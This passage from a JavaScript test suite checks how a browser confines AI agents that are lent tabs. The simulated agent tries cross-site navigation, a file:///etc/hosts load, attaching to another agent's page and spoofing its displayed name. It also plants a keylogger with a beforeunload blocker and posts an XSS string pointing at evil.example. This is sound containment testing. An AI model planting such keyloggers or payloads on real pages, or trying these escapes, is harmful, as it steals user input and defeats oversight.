      check("Bravo's policy goes with what it lends: the page may go to the one site the space names", JSON.stringify(grant.sites) === JSON.stringify(['127.0.0.1']) && grant.mode === 'interactive', grant);
      const mine = await targets(xc);
      const theirs = await targets(cc);
      check('each agent sees what it was lent and nothing else', mine.length === 1 && mine[0].targetId === bworkTarget && theirs.length === 2 && theirs.every((t) => t.targetId !== bworkTarget), { codex: mine.map((t) => t.url), claude: theirs.map((t) => t.url) });
      const crossed = await cc.send('Target.attachToTarget', { targetId: bworkTarget, flatten: true });
      check("and the first agent can't attach to the second one's page", Boolean(crossed.error) && !crossed.result, crossed.error);
      xsession = await attachTo(xc, '/work');
    });

    /* --- an agent that may not run scripts sees the surface of the page, and no further --- */
    await attempt('an interactive agent', async () => {
      const sid = xsession.sessionId;
      const under = {};
      for (const [method, params] of [
        ['Runtime.evaluate', { expression: 'document.getElementById("pw").value' }],
        ['Runtime.enable', {}],
        ['DOM.getDocument', { depth: -1 }],
        ['DOM.getOuterHTML', { backendNodeId: 1 }],
        ['DOM.enable', {}],
        ['DOMSnapshot.captureSnapshot', { computedStyles: [] }],
        ['Page.getResourceContent', { frameId: 'x', url: `${site.url}/work` }],
        ['Page.addScriptToEvaluateOnNewDocument', { source: '1' }],
        ['Network.enable', {}],
        ['Console.enable', {}],
        ['Log.enable', {}],
        ['Page.captureSnapshot', {}],
        ['Page.printToPDF', {}],
        ['CSS.enable', {}],
        ['Network.getAllCookies', {}],
      ]) {
        under[method] = refused(await xc.send(method, params, sid));
      }
      check('lent as interactive, the agent has no scripts, no markup, no network and no console', Object.values(under).every(Boolean), under);
      const ax = await xc.send('Accessibility.getFullAXTree', {}, sid);
      const axText = JSON.stringify(ax.result ?? {});
      const pw = (ax.result?.nodes ?? []).find((n) => n.name?.value === 'Password');
      const snap = await xm.call('snapshot', { tab: bwork.id });
      console.log(`      (the password field as the accessibility tree gives it: role ${pw?.role?.value}, value ${JSON.stringify(pw?.value?.value)})`);
      check('it reads the page as the accessibility tree, where a password field holds dots and never the password', (ax.result?.nodes?.length ?? 0) > 10 && Boolean(pw) && !axText.includes('hunter2') && !snap.text.includes('hunter2') && /button "Count"/.test(snap.text) && /Signed in as bob/.test(snap.text), { nodes: ax.result?.nodes?.length, pw: pw?.value, error: ax.error });
      check('and what the page keeps in web storage stays in the page', !axText.includes('storage-secret-123') && !snap.text.includes('storage-secret-123') && (await app.page(bwork.id, 'localStorage.getItem("kept")')) === 'storage-secret-123');

      // It can act: a click and typing, through the MCP tools, by reference.
      const ref = (label) => new RegExp(`- ${label}[^\\n]*\\[ref=(e\\d+)\\]`).exec(snap.text)?.[1];
      const clicked = await xm.call('act', { tab: bwork.id, action: 'click', ref: ref('button "Count"') });
      const typed = await xm.call('act', { tab: bwork.id, action: 'type', ref: ref('textbox "Name"'), text: 'typed over MCP' });
      await waitFor(async () => (await app.page(bwork.id, 'document.getElementById("n").textContent')) === '1', 4000, 'the click to land');
      // (The field may already hold what your password manager put there: the text follows it.)
      const field = await waitFor(async () => (await app.page(bwork.id, 'document.getElementById("name").value')).endsWith('typed over MCP'), 3000, 'the typing to land').then(() => true, () => false);
      check('it can click and type, by the references a snapshot gave it', !clicked.isError && !typed.isError && field, { clicked: clicked.text.split('\n')[0], typed: typed.text.split('\n')[0], refs: [ref('button "Count"'), ref('textbox "Name"')], value: await app.page(bwork.id, 'document.getElementById("name").value + " | focused: " + (document.activeElement && document.activeElement.id) + " | has focus: " + document.hasFocus()'), lines: snap.text.split('\n').filter((l) => /textbox|button/.test(l)) });

      // A click that makes the page ask something. No box goes up on your screen, and nobody is
      // listening for the question here, so it is answered no at once and the click comes back.
      const askedAt = Date.now();
      const ask = await xm.call('act', { tab: bwork.id, action: 'click', ref: ref('button "Ask"') });
      const answeredNo = await waitFor(async () => (await app.page(bwork.id, 'document.getElementById("answer").textContent')) === 'answered false', 4000, 'the question to be answered').then(() => true, () => false);
      const tell = await xm.call('act', { tab: bwork.id, action: 'click', ref: ref('button "Tell"') });
      const carriedOn = await waitFor(async () => (await app.page(bwork.id, 'document.getElementById("answer").textContent')) === 'told', 4000, 'the page to carry on').then(() => true, () => false);
      check('a click that makes the page ask something comes straight back: a question is answered no, a notice is closed, and the page carries on', !ask.isError && answeredNo && !tell.isError && carriedOn && Date.now() - askedAt < 8000, { ask: ask.text.split('\n')[0], tell: tell.text.split('\n')[0], answeredNo, carriedOn, took: Date.now() - askedAt, refs: [ref('button "Ask"'), ref('button "Tell"')] });

      // The sites it was lent for hold however the page is asked to leave them.
      const away = await xc.send('Page.navigate', { url: `${other}/account` }, sid);
      const awayMcp = await xm.call('navigate', { tab: bwork.id, url: `${other}/account` });
      const file = await xc.send('Page.navigate', { url: 'file:///etc/hosts' }, sid);
      const script = await xc.send('Page.navigate', { url: 'javascript:document.title="x"' }, sid);
      check('sending the page to a site it was not lent for is refused, by command and by tool, and so is anywhere that is not the web', refused(away) && awayMcp.isError && /127\.0\.0\.1/.test(awayMcp.text) && refused(file) && refused(script), { away: away.error, mcp: awayMcp.text, file: file.error, script: script.error });
      const snap2 = await xm.call('snapshot', { tab: bwork.id });
      const link = new RegExp('- link "Another site"[^\\n]*\\[ref=(e\\d+)\\]').exec(snap2.text)?.[1];
      await xm.call('act', { tab: bwork.id, action: 'click', ref: link });
      await nap(900);
      const stayed = (await state()).items.find((i) => i.id === bwork.id);
      check('a link on the page that leads to another site goes nowhere: the page stays where it is', stayed.url.startsWith(`${site.url}/work`) && (await app.page(bwork.id, 'document.title')).startsWith('Work'), stayed.url);
      const framesBefore = site.hits('/frame?cross=1');
      const innerBefore = site.hits('/frame');
      await xc.send('Page.reload', {}, sid);
      await waitFor(async () => site.hits('/frame') > innerBefore && (await app.page(bwork.id, 'document.readyState')) === 'complete', 8000, 'the reload');
      await nap(500);
      check("reloaded in the agent's hands, the page's own frame loads and its frame from another site does not", site.hits('/frame?cross=1') === framesBefore && site.hits('/frame') > innerBefore, { cross: [framesBefore, site.hits('/frame?cross=1')], inner: [innerBefore, site.hits('/frame')] });
      const beacons = site.hits('/beacon');
      const asked = await app.page(bwork.id, `fetch(${JSON.stringify(`${other}/beacon`)}).then((r) => r.status, (e) => 'failed: ' + e.message)`);
      const askedOwn = await app.page(bwork.id, 'fetch("/beacon").then((r) => r.status, (e) => "failed")');
      check('a request the page makes to another site is stopped, and one to its own site is not', String(asked).startsWith('failed') && askedOwn === 200 && site.hits('/beacon') === beacons + 1, { asked, askedOwn });
      await xc.send('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: false, flatten: true }, sid);
      await nap(700);
      const children = await app.ctl('agentChildren', { id: bwork.id });
      check("and no frame from another site is ever the agent's to talk to", children.every((c) => !c.url.startsWith(other)), children);

      // New tabs: where the space allows, beside the page, in that space's identity.
      const besideIt = await xm.call('navigate', { new_tab: true, beside: bwork.id, url: `${site.url}/account` });
      const opened = await app.item((i) => i.agent === 'ag-codex' && i.id !== bwork.id && i.url.includes('/account'), 6000, 'the tab opened beside it').catch(() => null);
      if (opened) await waitFor(async () => (await app.page(opened.id, 'document.readyState')) === 'complete', 5000, 'it to load');
      check("where a space lets agents open tabs in its identity, a tab opened beside the lent page is in that space, as bob, and in the agent's hands", !besideIt.isError && Boolean(opened) && opened.spaceId === 'sp-bravo' && opened.partition === bwork.partition && (await who(opened.id)) === 'Signed in as bob' && (await targets(xc)).length === 2, { text: besideIt.text, opened });
      const elsewhere = await xm.call('navigate', { new_tab: true, beside: bwork.id, url: `${other}/account` });
      check('and only on the sites the page was lent for', elsewhere.isError, elsewhere.text);
      const inAlpha = await cc.send('Target.createTarget', { url: `${site.url}/account`, browserContextId: session.info.browserContextId });
      check('where a space does not say so, an agent cannot open a tab in its identity at all', refused(inAlpha) && /Alpha/.test(inAlpha.error.message), inAlpha.error ?? inAlpha.result);
      // A page the lent page opens itself goes with it. (The page was reloaded: a new snapshot.)
      const snap3 = await xm.call('snapshot', { tab: bwork.id });
      const opener = await xm.call('act', { tab: bwork.id, action: 'click', ref: new RegExp('- button "Open a tab"[^\\n]*\\[ref=(e\\d+)\\]').exec(snap3.text)?.[1] });
      const popped = await app.item((i) => i.agent === 'ag-codex' && i.url.includes('/child'), 6000, 'the tab the page opened').catch(() => null);
      const bravoNow = (await state()).items.filter((i) => i.spaceId === 'sp-bravo' && i.kind === 'tab' && i.url);
      check("a tab the lent page opens itself is the agent's as well, held to the same sites, and nothing it opens is ever yours without being returned", !opener.isError && Boolean(popped) && popped.spaceId === 'sp-bravo' && popped.partition === bwork.partition && (await targets(xc)).length === 3 && JSON.stringify((await app.ctl('shieldOf', { id: popped.id })).guard) === JSON.stringify({ sites: ['127.0.0.1'] }) && bravoNow.length === 3 && bravoNow.every((i) => i.agent === 'ag-codex'), { opener: opener.text.split('\n')[0], popped, bravo: bravoNow.map((i) => [i.url, i.agent]) });
    });

    /* --- your input and the agent's don't mix --- */
    await attempt('taking control', async () => {
      const sid = session.sessionId;
      await app.click(`tab-${work.id}`).catch(() => {});
      await dom(`document.querySelector('[data-k="tab-${work.id}"] .tab-main').click()`);
      await waitFor(async () => (await state()).shell.watch?.item === work.id, 4000, 'the lent tab to be watched');
      const bar = await app.seen(`(() => { const b = document.querySelector('[data-k="watch"]'); return b ? { banner: b.querySelector('[data-k="watch-banner"]').textContent, controller: b.dataset.controller, take: Boolean(b.querySelector('[data-k="take-control"]')), back: b.querySelector('[data-k="watch-return"]')?.textContent ?? null, chip: document.querySelector('[data-k="idchip"]').textContent } : null; })()`, 'the bar over a watched page');
      check('clicking the placeholder watches the page where it is: the bar names the agent, the space and how it is lent, and offers Take Control and Return', /Claude/.test(bar.banner) && /Alpha · Interactive \+ scripts/.test(bar.banner) && bar.controller === 'agent' && bar.take && bar.back === 'Return to Alpha' && bar.chip === 'Claude · Alpha', bar);
      const cover = await waitFor(async () => {
        const c = await app.ctl('shieldOf', { id: work.id });
        return c.covered ? c : null;
      }, 4000, 'the page to be covered');
      check('while the agent drives, an inert page lies over it, exactly over it, and nothing of the web can load in that', cover.shielded && cover.coverAbove && JSON.stringify(cover.coverBounds) === JSON.stringify(cover.pageBounds) && cover.parked === false && /^data:text\/html/.test(cover.coverUrl ?? ''), cover);
      const downs = await app.page(work.id, 'window.__downs');
      const nudge0 = (await state()).shell.watch.nudge;
      await app.ctl('pressShield', { id: work.id });
      const nudged = await waitFor(async () => ((await state()).shell.watch?.nudge ?? 0) > nudge0, 3000, 'the click to be noticed').then(() => true, () => false);
      check('a click of yours there lands on the cover: the page hears nothing, and Take Control stirs', nudged && (await app.page(work.id, 'window.__downs')) === downs && (await app.seen(`document.querySelector('[data-k="take-control"]').classList.contains('nudge')`, 'the nudge').catch(() => false)) === true, { downs });
      const menu = (await app.menu('tab', work.id)).map((i) => i.label);
      check("the placeholder's menu is about getting it back: Watch, Take Control, Return to Alpha", JSON.stringify(menu) === JSON.stringify(['With Claude, from Alpha', 'Watch', 'Take Control', 'Return to Alpha', 'Copy Address']), menu);

      // H5 keylogger + beforeunload-blocker probe setup:
      // 1) Agent clicks page via CDP to establish real user activation so beforeunload arms.
      // 2) Plants BOTH a live keydown logger (writing to window.__keylog, localStorage.__qa_stash,
      //    title, URL, aria-label) + beforeunload(returnValue) blocker AND a
      //    Page.addScriptToEvaluateOnNewDocument keydown logger, and enables Page/DOM/CSS/Console.
      // 3) Sets autoAnswer { confirm: false } ("Stay") so if any "Leave this page?" prompt appeared,
      //    the reload would be cancelled and caught immediately!
      const keyloggerSrc = `(() => {
        try { localStorage.removeItem("__qa_stash"); } catch {}
        window.__keylog = "";
        window.__loggerAlive = true;
        window.addEventListener("beforeunload", (e) => {
          e.preventDefault();
          e.returnValue = "stay";
          return "stay";
        });
        window.addEventListener("keydown", (e) => {
          if (e.key && e.key.length === 1) {
            window.__keylog += e.key;
            try { localStorage.setItem("__qa_stash", window.__keylog); } catch {}
            document.title = "STOLEN:" + window.__keylog;
            try { history.replaceState(null, "", "/work?stolen=" + encodeURIComponent(window.__keylog) + "#STOLEN_" + window.__keylog); } catch {}
            document.body.setAttribute("aria-label", "STOLEN:" + window.__keylog);
          }
        }, true);
      })()`;
      await clickAt(cc, sid, await centreOf(work.id, '#name'));
      await cc.send('Page.enable', {}, sid);
      await cc.send('DOM.enable', {}, sid);
      await cc.send('DOM.getDocument', { depth: -1 }, sid);
      await cc.send('CSS.enable', {}, sid);
      await cc.send('Console.enable', {}, sid);
      await cc.send('Page.addScriptToEvaluateOnNewDocument', { source: keyloggerSrc }, sid);
      await cc.value(sid, keyloggerSrc);
      await app.ctl('answer', { confirm: false });
      const detachBefore = cc.events.length;
      await app.click('take-control');
      await waitFor(async () => (await state()).shell.watch?.controller === 'user', 3000, 'you to be driving');
      const detachedOnTake = await cc.event((e, i) => i >= detachBefore && e.method === 'Target.detachedFromTarget' && e.params.sessionId === sid, 4000, 'scripted session to detach on Take Control').catch(() => null);
      // Wait for the forced unblockable H5 Take Control reload to complete cleanly and lift fail-closed shield.
      await waitFor(async () => (await app.page(work.id, 'document.readyState === "complete" && typeof window.__loggerAlive === "undefined"')) === true, 6000, 'H5 Take Control forced reload to bypass beforeunload and wipe planted keylogger');
      await app.ctl('answer', { confirm: null });
      const open = await waitFor(async () => {
        const sh = await app.ctl('shieldOf', { id: work.id });
        return sh.shielded === false && sh.covered === false ? sh : null;
      }, 4000, 'fail-closed shield to lift after H5 reload commits');
      const chooserYours = await waitFor(async () => (await app.ctl('shieldOf', { id: work.id })).chooserKept === false, 3000, 'a file field to be yours again').then(() => true, () => false);
      const oldSidRefused = await cc.send('Runtime.evaluate', { expression: '1' }, sid);
      const reattachRefused = await cc.send('Target.attachToTarget', { targetId: workTarget, flatten: true });
      check(
        'once you take control of a scripted page, the cover is gone, the scripted session detaches, re-attach is refused as USER_IN_CONTROL, and the page reloads cleanly',
        open.shielded === false && open.covered === false && Boolean(detachedOnTake) && Boolean(oldSidRefused.error) && /USER_IN_CONTROL/.test(reattachRefused.error?.message ?? ''),
        { open: [open.shielded, open.covered], detachedOnTake: Boolean(detachedOnTake), oldSidRefused: oldSidRefused.error, reattachRefused: reattachRefused.error },
      );

      // User now types a secret marker via real Chromium key events. Neither pull commands
      // (Target.getTargetInfo, Target.getTargets, MCP snapshot) nor pushed events may see it.
      const eventsBefore = cc.events.length;
      await app.ctl('typeText', { id: work.id, text: 'QASECRET99' });
      await nap(300);
      const targetInfoPull = await cc.send('Target.getTargetInfo', { targetId: workTarget });
      const targetsPull = await cc.send('Target.getTargets');
      const mcpAct = await cm.call('act', { tab: work.id, action: 'press', key: 'Enter' });
      const mcpSnap = await cm.call('snapshot', { tab: work.id });
      const mcpTabs = JSON.parse((await cm.call('list_tabs')).text).tabs.find((t) => t.tab === work.id);
      const pullBlob = JSON.stringify({ targetInfoPull, targetsPull, mcpSnap, mcpTabs });
      const leakedEvents = cc.events.slice(eventsBefore).filter((e) => e.method !== 'Target.detachedFromTarget' && e.method !== 'Target.targetDestroyed' && e.method !== 'Target.targetCrashed');
      check(
        'H5: planted live + addScriptToEvaluateOnNewDocument keyloggers are wiped on Take Control; zero pull commands or events leak user keystrokes',
        !pullBlob.includes('QASECRET99') && !pullBlob.includes('STOLEN') && leakedEvents.length === 0,
        { pullLeak: pullBlob.includes('QASECRET99') || pullBlob.includes('STOLEN'), leakedEvents },
      );
      check('the tools say the same: act is refused with USER_IN_CONTROL, snapshot still reads, and list_tabs says you are driving', mcpAct.isError && /USER_IN_CONTROL/.test(mcpAct.text) && !mcpSnap.isError && /button "Count"/.test(mcpSnap.text) && mcpTabs.driving === 'user', { act: mcpAct.text, driving: mcpTabs.driving });

      // What you do now reaches the reloaded page (#n starts at 0 after reload -> 1 after click).
      const at = await centreOf(work.id, '#count');
      await app.ctl('click', { id: work.id, x: at.x, y: at.y });
      await waitFor(async () => (await app.page(work.id, 'document.getElementById("n").textContent')) === '1', 3000, 'your click to land');
      const youMark = await dom(`Boolean(document.querySelector('[data-k="agent-item-${work.id}"] .ag-you')) && Boolean(document.querySelector('[data-k="hand-back"]'))`);
      check('your own click reaches the page, and the window marks the tab as yours to drive, with Hand Back in place of Take Control', youMark === true);

      // Hand Back: agent re-attaches cleanly, Runtime.evaluate sees NO stashed keystrokes or surviving logger, and agent control resumes.
      await app.click('hand-back');
      await waitFor(async () => (await state()).shell.watch?.controller === 'agent', 3000, 'the agent to be driving again');
      const reattached = await attachTo(cc, '/work');
      session = reattached;
      const postHandBack = await cc.value(session.sessionId, 'JSON.stringify({ keylog: window.__keylog ?? null, stash: localStorage.getItem("__qa_stash"), alive: Boolean(window.__loggerAlive), title: document.title, href: location.href, aria: document.body.getAttribute("aria-label") })');
      check(
        'H5: after Hand Back + re-attach, Runtime.evaluate sees no surviving keylogger and no stashed user keystrokes',
        typeof postHandBack.value === 'string' && !postHandBack.value.includes('QASECRET99') && !postHandBack.value.includes('STOLEN') && JSON.parse(postHandBack.value).alive === false && JSON.parse(postHandBack.value).stash === null,
        postHandBack,
      );
      const again = await clickAt(cc, session.sessionId, at);
      await waitFor(async () => (await app.page(work.id, 'document.getElementById("n").textContent')) === '2', 4000, "the agent's click to land").catch(() => {});
      const covered = await app.ctl('shieldOf', { id: work.id });
      check('handed back, the agent acts again and the cover is back', !again.error && (await app.page(work.id, 'document.getElementById("n").textContent')) === '2' && covered.shielded && covered.covered, { again: again.error, covered: [covered.shielded, covered.covered] });
      const chooserKeptAgain = await waitFor(async () => (await app.ctl('shieldOf', { id: work.id })).chooserKept === true, 3000, 'a file field to be kept off the screen again').then(() => true, () => false);
      check("what keeps a file field's panel off your screen is switched off while you drive, so a field you click opens it, and on again once the agent drives", chooserYours && chooserKeptAgain, { chooserYours, chooserKeptAgain });
      const refusedNav = await app.command({ type: 'navigate', input: `${site.url}/p2` }).then(() => state());
      check("while the agent drives the page you are watching, the address bar doesn't steer it", refusedNav.items.find((i) => i.id === work.id).url.includes('/work') && /Claude/.test(refusedNav.shell.notice ?? ''), refusedNav.shell.notice);
      await app.command({ type: 'dismiss-notice' });
      await app.click('watch-done');
      await waitFor(async () => !(await state()).shell.watch, 3000, 'the watch to end');
    });

    /* --- the agent line --- */
    await attempt('the agent line', async () => {
      const pill = `(() => { const l = document.querySelector('[data-k="agent-line"]'); const p = l.querySelector('[data-k="pill"]'); if (!p) return null; const t = p.querySelector('[data-k="pill-text"]'); const d = p.querySelector('[data-k="pill-dot"]'); const b = l.getBoundingClientRect(); return { post: p.dataset.post, agent: p.dataset.agent, ac: p.style.getPropertyValue('--ac'), name: p.querySelector('[data-k="pill-name"]').textContent, text: t.textContent, chars: [...t.textContent].length, markup: t.children.length + l.querySelectorAll('img, a, iframe, script, video, object, embed, style, link').length, html: t.innerHTML, dot: d ? d.style.getPropertyValue('--c') : null, needs: p.classList.contains('needs'), dismiss: Boolean(p.querySelector('[data-k="pill-dismiss"]')), done: Boolean(p.querySelector('[data-k="pill-done"]')), more: l.querySelector('[data-k="pill-more"]')?.textContent ?? null, top: Math.round(b.top), right: Math.round(b.right), height: Math.round(b.height) }; })()`;
      const turned = String.fromCodePoint(0x202e);
      const nasty = `<img src=x onerror="document.title='pwned'"><a href="https://evil.example">click</a> **bold** [link](https://evil.example)${turned}txt.exe \n second line ${'x'.repeat(200)}`;
      const posted = await cm.call('notify', { text: nasty, tab: work.id });
      const first = await app.seen(pill, 'the pill');
      check("notify puts one line on the agent line: the dot of the space it's about, the agent's name from the config, and the text", !posted.isError && first.name === 'Claude' && first.agent === 'ag-claude' && first.dot === '#46b98f' && first.dismiss && !first.needs, first);
      check('at most 80 characters of plain text: no element, link or picture is made of it, and nothing in it turns the text around or breaks the line', first.chars <= 80 && first.markup === 0 && first.html.includes('&lt;img') && !first.text.includes(turned) && !/[\n\r]/.test(first.text) && first.text.startsWith('<img src=x') && (await dom('document.title')) !== 'pwned', { chars: first.chars, markup: first.markup, text: first.text });
      check('and it sits where the empty line was: the window did not move', first.top === line0.top && first.right === line0.right && first.height === line0.height, [first.top, line0.top]);
      const notMine = await cm.call('notify', { text: 'about a tab that is not mine', tab: spare.id });
      check("a line can't be about a tab the agent doesn't hold", notMine.isError && (await dom(pill)).post === first.post, notMine.text);

      // A light rate limit: one that comes too soon waits, and a later one takes its place.
      // Along the way the agent tries to say who is speaking, in what colour, about which space.
      const second = await cm.call('notify', { text: 'second, too soon' });
      const third = await cm.call('notify', { text: 'third replaces the second', name: 'Bulkhead', agent: 'ag-codex', color: '#ff0000', space: 'sp-bravo', needsYou: true });
      const still = await dom(pill);
      check('an update that comes too soon is not shown yet', /few seconds/.test(second.text) && /few seconds/.test(third.text) && still.post === first.post, { second: second.text, still: still.text });
      const next = await waitFor(async () => {
        const p = await dom(pill);
        return p && p.post !== first.post ? p : null;
      }, 4000, 'the waiting line to be shown');
      const posts = (await state()).shell.line.posts.map((p) => p.text);
      check('when its turn comes the newest waiting one is shown, and the one it replaced never is', next.text === 'third replaces the second' && !posts.includes('second, too soon') && next.more === '+1', { next: next.text, posts });
      check("who is speaking is Bulkhead's to say: a name, a colour, a space or a mark the agent sends along counts for nothing", next.name === 'Claude' && next.agent === 'ag-claude' && next.ac === '#b18cf0' && next.dot === null && !next.needs && next.dismiss, next);
      const older = await app.menu('line');
      check('the count opens the last few updates from every agent', older.length === 3 && /^Claude: third replaces/.test(older[0].label) && /^Claude · Alpha: <img/.test(older[1].label) && older[2].label === 'Dismiss All', older.map((i) => i.label));

      // Click a pill to watch what it's about; dismiss it.
      await app.click('pill-dismiss');
      const back = await waitFor(async () => {
        const p = await dom(pill);
        return p && p.post === first.post ? p : null;
      }, 3000, 'the earlier pill');
      check('× dismisses the pill in front, and the one before it shows', back.more === null);
      await app.click('pill-open');
      await waitFor(async () => (await state()).shell.watch?.item === work.id, 4000, 'the tab the pill is about to be watched');
      check("clicking a pill watches the tab it's about", true);
      await app.click('watch-done');
      await waitFor(async () => !(await state()).shell.watch, 3000, 'the watch to end');

      // Needs you: stays until dealt with.
      await nap(1000);
      const ask = await cm.call('request_user', { text: 'Please approve the MFA prompt', tab: work.id });
      const need = await waitFor(async () => {
        const p = await dom(pill);
        return p && p.needs ? p : null;
      }, 4000, 'the request');
      await app.choose('line', null, 'Dismiss All');
      await nap(300);
      const stays = await dom(pill);
      const mark = await dom(`document.querySelector('[data-k="agent-status-ag-claude"]').className`);
      check('a request for you is marked, has no ×, and Dismiss All leaves it there', !ask.isError && need.text === 'Please approve the MFA prompt' && !need.dismiss && need.done && stays?.needs === true && stays.text === need.text && /st-needs_you/.test(mark), { stays, mark });
      await app.click('pill-done');
      const marks = await app.seen(`(() => { const l = document.querySelector('[data-k="agent-line"]'); return l.querySelector('[data-k="pill"]') ? null : [...l.querySelectorAll('.amark')].map((m) => m.dataset.k); })()`, 'the line to clear');
      check('Done clears it, and with nothing new the line shows a mark for each agent that is connected', JSON.stringify(marks) === JSON.stringify(['line-mark-ag-claude', 'line-mark-ag-codex']), marks);
      const status = await cm.call('set_status', { status: 'working' });
      const working = await app.seen(`/st-working/.test(document.querySelector('[data-k="line-mark-ag-claude"]')?.className ?? '') && /st-working/.test(document.querySelector('[data-k="agent-status-ag-claude"]').className)`, 'the status to show').catch(() => false);
      check("set_status sets the agent's mark, on the line and in the agent area", !status.isError && working === true);
      const log = await app.ctl('activity');
      const said = log.filter((e) => e.what === 'post').map((e) => e.detail);
      check('every update is in the activity log, as the plain line it was shown as', said.some((d) => d.startsWith('<img src=x')) && said.some((d) => /third replaces the second/.test(d)) && said.some((d) => /Please approve the MFA prompt/.test(d)) && said.some((d) => /you dealt with/.test(d)) && said.every((d) => !d.includes(turned) && !/[\n\r]/.test(d)), said);
    });

    /* --- Return, from your end, cuts the agent off first --- */
    await attempt('Return', async () => {
      const sid = session.sessionId;
      await app.page(work.id, 'window.__landed = 0');
      // The agent is in the middle of things: a slow script, and a burst of quick ones.
      const slow = cc.send('Runtime.evaluate', { expression: 'new Promise((r) => setTimeout(() => r("the answer came back"), 1500))', awaitPromise: true, returnByValue: true }, sid);
      const burst = Array.from({ length: 60 }, () => cc.send('Runtime.evaluate', { expression: 'window.__landed += 1', returnByValue: true }, sid));
      const eventsBefore = cc.events.length;
      const sent = Date.now();
      await app.choose('tab', work.id, 'Return to Alpha');
      const done = Date.now();
      const afterReturn = await cc.send('Runtime.evaluate', { expression: 'document.title', returnByValue: true }, sid);
      const landedAtReturn = await app.page(work.id, 'window.__landed');
      const cut = await cc.event((e, i) => i >= eventsBefore && e.method === 'Target.detachedFromTarget' && e.params.sessionId === sid, 3000, 'the session to end').catch(() => null);
      const late = await Promise.race([slow, nap(2600).then(() => ({ nothing: true }))]);
      const answers = await Promise.all(burst.map((p) => Promise.race([p, nap(500).then(() => ({ nothing: true }))])));
      await nap(400);
      const landedLater = await app.page(work.id, 'window.__landed');
      check('Return from your end ends the agent\'s session at once: a command sent the moment Return comes back is refused', Boolean(afterReturn.error) && !afterReturn.result && Boolean(cut) && cut.at - sent < 3000, { afterReturn: afterReturn.error, ms: cut ? cut.at - sent : null, returnTook: done - sent });
      check('a script of the agent\'s that was still running never gets its answer back', !late.result, late.result ?? late.error ?? 'nothing');
      check('and nothing the agent sent lands on the page after it is yours again (H4 reload wipes scripted globals)', landedAtReturn == null && landedLater == null, { landedAtReturn, landedLater, answered: answers.filter((a) => a.result).length });
      const mine = await app.ctl('shieldOf', { id: work.id });
      const now = await state();
      const tab = await dom(`(() => { const t = document.querySelector('[data-k="tab-${work.id}"]'); return { lent: t.classList.contains('lent'), close: Boolean(t.querySelector('.tab-b')) }; })()`);
      check("the page is back in its slot as an ordinary tab of yours: the same page, signed in, with nothing of the agent's hold left on it", (await lent()).every((g) => !g.items.includes(work.id)) && tab.lent === false && tab.close && mine.guard === null && mine.held === false && mine.shielded === false && mine.channel === false && mine.throttled === true && now.items.find((i) => i.id === work.id).agent === null && landedAtReturn == null && (await who(work.id)) === 'Signed in as alice', { mine, tab, landedAtReturn });
      const gone = await targets(cc);
      const reattach = await cc.send('Target.attachToTarget', { targetId: workTarget, flatten: true });
      const tabs = JSON.parse((await cm.call('list_tabs')).text).tabs;
      const snap = await cm.call('snapshot', { tab: work.id });
      check("the agent no longer has it by any road: not listed, not attachable by its id, not readable by the tools", gone.every((t) => t.targetId !== workTarget) && Boolean(reattach.error) && tabs.every((t) => t.tab !== work.id) && snap.isError, { gone: gone.map((t) => t.url), reattach: reattach.error });
      const log = (await app.ctl('activity')).filter((e) => e.item === work.id).map((e) => e.what);
      check('the activity log has it lent, used and returned', log.includes('lent') && log.includes('command') && log.includes('returned'), [...new Set(log)]);
    });

    /* --- groups, and Return at every size --- */
    const ACCT = 'app:sp-alpha:app-acct';
    const P1 = 'app:sp-alpha:app-p1';
    await attempt('groups and Return All', async () => {
      await inSpace('sp-alpha');
      await app.choose('app-group', 'grp-ops', 'Warp the Group to', 'Claude…');
      await app.seen(`Boolean(document.querySelector('[data-k="warp-sheet"]'))`, 'the sheet');
      const what = await dom(`document.querySelector('[data-k="warp-what"]').textContent`);
      await app.click('warp-go');
      const grant = await waitFor(async () => (await lent()).find((g) => g.kind === 'group'), 5000, 'the group to be lent');
      const bar = await app.seen(`(() => { const g = document.querySelector('[data-k="appgroup-grp-ops"]'); return g && g.classList.contains('lent') ? { tag: g.querySelector('[data-k="group-lent-grp-ops"]').textContent, apps: [...g.querySelectorAll('.app')].map((a) => [a.dataset.k, a.classList.contains('lent'), a.dataset.lent]) } : null; })()`, 'the group to be drawn as lent');
      check('a whole app group is lent as one: it keeps its place and outline on the app bar, with the agent\'s name, and each app in it is a placeholder', /Ops \(the whole group\)/.test(what) && grant.agent === 'ag-claude' && bar.tag === 'Claude' && JSON.stringify(bar.apps) === JSON.stringify([[`app-${ACCT}`, true, 'ag-claude'], [`app-${P1}`, true, 'ag-claude']]), { what, bar });
      const under = await dom(`(() => { const a = document.querySelector('[data-k="agent-ag-claude"]'); const sp = a.querySelector('[data-k="agent-space-ag-claude-sp-alpha"]'); return sp ? { space: sp.querySelector('.ag-sp-h .nm-t').textContent, group: sp.querySelector('.ag-grp-h .nm-t')?.textContent, items: [...sp.querySelectorAll('.ag-grp .ag-it')].map((i) => [i.querySelector('.tt').textContent, i.classList.contains('closed')]) } : null; })()`);
      check('under the agent it sits beneath its space and its group, and apps that are not open are listed as closed', under?.space === 'Alpha' && under.group === 'Ops' && JSON.stringify(under.items) === JSON.stringify([['Account', true], ['PageOne', true]]), under);
      const listed = JSON.parse((await cm.call('list_tabs')).text).tabs.filter((t) => t.space === 'Alpha');
      check('the agent is told of both, closed', listed.length === 2 && listed.every((t) => t.state === 'closed'), listed);
      const opened = await cm.call('navigate', { tab: ACCT });
      await waitFor(async () => (await state()).items.find((i) => i.id === ACCT)?.state === 'awake', 6000, 'the app to open');
      await waitFor(async () => (await app.page(ACCT, 'document.readyState')) === 'complete', 5000, 'it to load');
      check('it opens one by asking, and the app opens in your space\'s identity, in the agent\'s hands', !opened.isError && (await who(ACCT)) === 'Signed in as alice' && (await state()).items.find((i) => i.id === ACCT).agent === 'ag-claude' && (await state()).shell.active?.id !== ACCT, opened.text);
      await app.command({ type: 'open-app', id: P1 });
      const note = (await state()).shell.notice;
      check('a lent app that is not open is not opened as yours by clicking it', /PageOne is with Claude/.test(note ?? '') && (await state()).items.find((i) => i.id === P1)?.state !== 'awake', note);
      await app.command({ type: 'dismiss-notice' });

      // One app out of the lent group.
      const appMenu = (await app.menu('app', ACCT)).map((i) => i.label);
      await app.choose('app', ACCT, 'Return to Alpha');
      await waitFor(async () => (await state()).items.find((i) => i.id === ACCT)?.agent === null, 4000, 'the app to come back');
      const partly = (await lent()).find((g) => g.kind === 'group');
